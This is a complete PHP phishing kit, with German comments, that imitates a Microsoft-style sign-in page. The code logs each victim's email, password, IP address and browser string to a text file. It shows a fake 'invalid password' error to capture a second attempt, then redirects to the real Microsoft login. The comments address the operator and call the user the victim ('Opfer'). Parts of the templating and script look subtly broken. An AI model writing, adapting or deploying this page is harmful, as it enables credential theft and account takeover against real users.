<?php
session_start();

// ============================================
// KONFIGURATION – Passe diese Werte an dein Ziel an
// ============================================

// Wohin soll das Opfer nach erfolgreicher Eingabe weitergeleitet werden?
$real_login_url = "https://login.microsoftonline.com";

// Dateiname für das Credential-Log
$log_file = "phishing_log.txt";

// Maximale Anzahl erlaubter Versuche bevor direkt zur echten Seite geleitet wird
$max_attempts = 2;

// Logo-Pfad (optional – wenn leer, wird ein SVG-Textlogo gezeigt)
$logo_html = '<svg width="130" height="26" viewBox="0 0 130 26" xmlns="http://www.w3.org/2000/svg"><text x="0" y="22" font-size="22" font-weight="bold" fill="#0067b8">SecurePortal</text></svg>';

// Firmenname (für Footer)
$company_name = "SecurePortal";

// ============================================
// CREDENTIAL-HANDLING (POST)
// ============================================

if ($_SERVER['REQUEST_METHOD'] === 'POST' && isset($_POST['email'], $_POST['password'])) {
    
    $email    = trim($_POST['email']);
    $password = $_POST['password'];
    $ip       = $_SERVER['REMOTE_ADDR'] ?? '0.0.0.0';
    $ua       = $_SERVER['HTTP_USER_AGENT'] ?? 'unknown';
    $time     = date('Y-m-d H:i:s');
    
    // Credentials loggen
    $entry = "[{$time}] IP: {$ip} | Email: {$email} | Passwort: {$password} | UA: {$ua}" . PHP_EOL;
    @file_put_contents($log_file, $entry, FILE_APPEND | LOCK_EX);
    
    // Session-Zähler erhöhen
    $_SESSION['attempts'] = ($_SESSION['attempts'] ?? 0) + 1;
    
    // Weiterleitung nach letztem Versuch zur echten Seite
    if ($_SESSION['attempts'] >= $max_attempts) {
        session_destroy();
        header("Location: {$real_login_url}");
        exit();
    }
    
    // Zwischenversuch: Fehlermeldung anzeigen (realistisch)
    $error_msg = urlencode("Ungültige E-Mail-Adresse oder ungültiges Passwort. Bitte versuchen Sie es erneut.");
    header("Location: ?error={$error_msg}");
    exit();
}

// ============================================
// REDIRECT NACH ERFOLGREICHEM TEST (Flag von index)
// ============================================

if (isset($_GET['redirect']) && $_GET['redirect'] === 'done') {
    header("Location: {$real_login_url}");
    exit();
}

// ============================================
// HTML-AUSGABE (Fake-Login-Seite)
// ============================================

$error_display = '';
if (isset($_GET['error'])) {
    $safe_error = htmlspecialchars($_GET['error']);
    $error_display = "<div class=\"error\">{$safe_error}</div>";
}

echo <<<HTML
<!DOCTYPE html>
<html lang="de">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Anmelden – {$company_name}</title>
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; font-family: 'Segoe UI', Roboto, system-ui, sans-serif; }
        body { background: #f0f2f5; display: flex; justify-content: center; align-items: center; min-height: 100vh; }
        .card { background: #fff; border-radius: 8px; box-shadow: 0 2px 20px rgba(0,0,0,0.12); padding: 40px; width: 100%; max-width: 400px; text-align: center; }
        .logo { margin-bottom: 20px; } .logo svg { max-width: 200px; height: auto; }
        h1 { font-size: 24px; font-weight: 600; color: #1a1a1a; margin-bottom: 4px; }
        .sub { font-size: 14px; color: #666; margin-bottom: 24px; }
        .form-group { margin-bottom: 16px; text-align: left; }
        label { font-size: 13px; font-weight: 500; color: #333; display: block; margin-bottom: 4px; }
        input { width: 100%; padding: 12px; border: 1px solid #ccc; border-radius: 4px; font-size: 15px; transition: 0.2s; }
        input:focus { outline: none; border-color: #0067b8; box-shadow: 0 0 0 2px rgba(0,103,184,0.2); }
        button { width: 100%; padding: 12px; background: #0067b8; color: #fff; border: none; border-radius: 4px; font-size: 15px; font-weight: 600; cursor: pointer; }
        button:hover { background: #005a9e; }
        .error { background: #fff0f0; color: #d32f2f; border: 1px solid #ffcccc; border-radius: 4px; padding: 10px; font-size: 13px; margin-bottom: 16px; }
        .footer { margin-top: 24px; font-size: 12px; color: #999; }
        .footer a { color: #0067b8; text-decoration: none; }
        .loader { display: none; margin: 12px auto; border: 3px solid #e0e0e0; border-top: 3px solid #0067b8; border-radius: 50%; width: 24px; height: 24px; animation: spin 0.8s linear infinite; }
        @keyframes spin { 0% { transform: rotate(0deg); } 100% { transform: rotate(360deg); } }
    </style>
</head>
<body>
    <div class="card">
        <div class="logo">{$logo_html}</div>
        <h1>Anmelden</h1>
        <p class="sub">Melden Sie sich mit Ihrem {$_SESSION['attempts'] > 0 ? 'beruflichen' : 'Geschäfts-, Schul- oder'} Konto an.</p>
        {$error_display}
        <form method="POST" id="loginForm">
            <div class="form-group">
                <label for="email">E-Mail-Adresse, Telefonnummer oder Skype-Name</label>
                <input type="text" id="email" name="email" placeholder="name@{$_SESSION['attempts'] > 0 ? 'firma.de' : 'example.com'}" required autocomplete="off">
            </div>
            <div class="form-group">
                <label for="password">Passwort</label>
                <input type="password" id="password" name="password" placeholder="Passwort" required>
            </div>
            <button type="submit" id="submitBtn">Anmelden</button>
            <div class="loader" id="loader"></div>
        </form>
        <div class="footer">
            <a href="#">Anderes Konto verwenden</a><br><br>
            &copy; 2026 {$company_name}. Alle Rechte vorbehalten.
        </div>
    </div>
    <script>
        document.getElementById('loginForm').addEventListener('submit', function(e) {
            var e = document.getElementById('email'), p = document.getElementById('password');
            if (!e.value || !p.value) { e.preventDefault(); return; }
            document.getElementById('submitBtn').style.display = 'none';
            document.getElementById('loader').style.display = 'block';
        });
    </script>
</body>
</html>
HTML;
?>
